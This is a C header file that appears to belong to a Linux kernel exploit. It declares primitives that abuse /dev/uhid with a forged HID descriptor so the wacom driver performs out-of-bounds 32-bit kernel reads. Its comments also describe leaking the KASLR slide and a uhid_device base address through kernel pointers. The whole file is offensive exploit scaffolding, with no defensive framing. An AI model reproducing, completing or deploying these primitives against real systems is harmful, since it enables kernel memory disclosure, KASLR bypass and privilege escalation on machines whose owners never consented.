#ifndef KOZ_ANCHOR_H
#define KOZ_ANCHOR_H

#include "common.h"

#define KOZ_MAX_EV 64

int  koz_event_snapshot(char names[KOZ_MAX_EV][16]);
int  koz_event_find_new(const char old[KOZ_MAX_EV][16], int nold,
                        const char *phys, const char *name_hint,
                        char *out, size_t cap);

/* One uhid digitizer ("anchor").  Its HID descriptor carries a forged
 * ToolSerial usage array, so a report makes the wacom driver read 32 bits
 * out of the uhid_device at a chosen word index. */
struct koz_anchor {
    int fd;                 /* /dev/uhid */
    int evfd;               /* evdev node of the anchor */
    unsigned idx;           /* forged usage index */
    char node[32];
    char phys[64];
};

int  koz_anchor_create(struct koz_anchor *a, unsigned idx);
int  koz_anchor_create_on(struct koz_anchor *a, int fd, unsigned idx);
void koz_anchor_destroy_on(struct koz_anchor *a);
void koz_anchor_close(struct koz_anchor *a);
int  koz_anchor_read32(struct koz_anchor *a, unsigned *out);
int  koz_anchor_writable(struct koz_anchor *a);

/* KASLR slide from the per-device uhid worker function pointer. */
int  koz_leak_slide(unsigned long long *slide);

/* Host anchor plus its uhid_device base, via the waitq self pointer. */
int  koz_leak_host(struct koz_anchor *host, unsigned long long *base);

#endif
